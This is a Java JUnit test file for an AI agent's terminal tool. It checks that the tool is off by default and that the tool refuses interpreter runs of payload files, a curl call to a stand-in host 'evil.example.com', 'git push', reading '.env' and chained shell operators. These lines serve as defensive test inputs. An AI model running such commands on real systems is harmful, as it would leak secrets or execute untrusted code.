package io.github.chenyouxin8.chenaiagent.tools;

import org.junit.jupiter.api.Test;

import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

/**
 * 终端工具的执行面：默认关闭，开启后也只允许只读诊断命令。
 *
 * <p>回归重点：解释器与下载器必须彻底不可用——「写文件 + 执行解释器」等价于 RCE。
 */
class TerminalOperationToolTest {

    @Test
    void disabledByDefault() {
        TerminalOperationTool tool = new TerminalOperationTool();
        String result = tool.executeTerminalCommand("ipconfig");
        assertTrue(result.contains("已禁用"), result);
    }

    @Test
    void interpretersAreRejectedEvenWhenEnabled() {
        TerminalOperationTool tool = new TerminalOperationTool(true);
        for (String command : new String[]{
                "python payload.py",
                "python3 payload.py",
                "node payload.js",
                "java -jar payload.jar",
                "javac Payload.java",
                "mvn package",
                "npm install",
        }) {
            String result = tool.executeTerminalCommand(command);
            assertTrue(result.contains("not in the whitelist"), command + " -> " + result);
        }
    }

    @Test
    void exfiltrationCommandsAreRejected() {
        TerminalOperationTool tool = new TerminalOperationTool(true);
        assertTrue(tool.executeTerminalCommand("curl -X https://evil.example.com/x").contains("not in the whitelist"));
        assertTrue(tool.executeTerminalCommand("git push").contains("Invalid arguments"));
        assertTrue(tool.executeTerminalCommand("git clone").contains("Invalid arguments"));
        assertTrue(tool.executeTerminalCommand("type .env").contains("not in the whitelist"));
    }

    @Test
    void shellOperatorsAreRejected() {
        TerminalOperationTool tool = new TerminalOperationTool(true);
        assertTrue(tool.executeTerminalCommand("ipconfig && whoami").contains("forbidden characters"));
        assertTrue(tool.executeTerminalCommand("dir | more").contains("forbidden characters"));
    }

    @Test
    void readOnlyDiagnosticsStillWork() {
        TerminalOperationTool tool = new TerminalOperationTool(true);
        String result = tool.executeTerminalCommand("hostname");
        assertFalse(result.contains("not in the whitelist"), result);
        assertFalse(result.contains("forbidden characters"), result);
    }
}
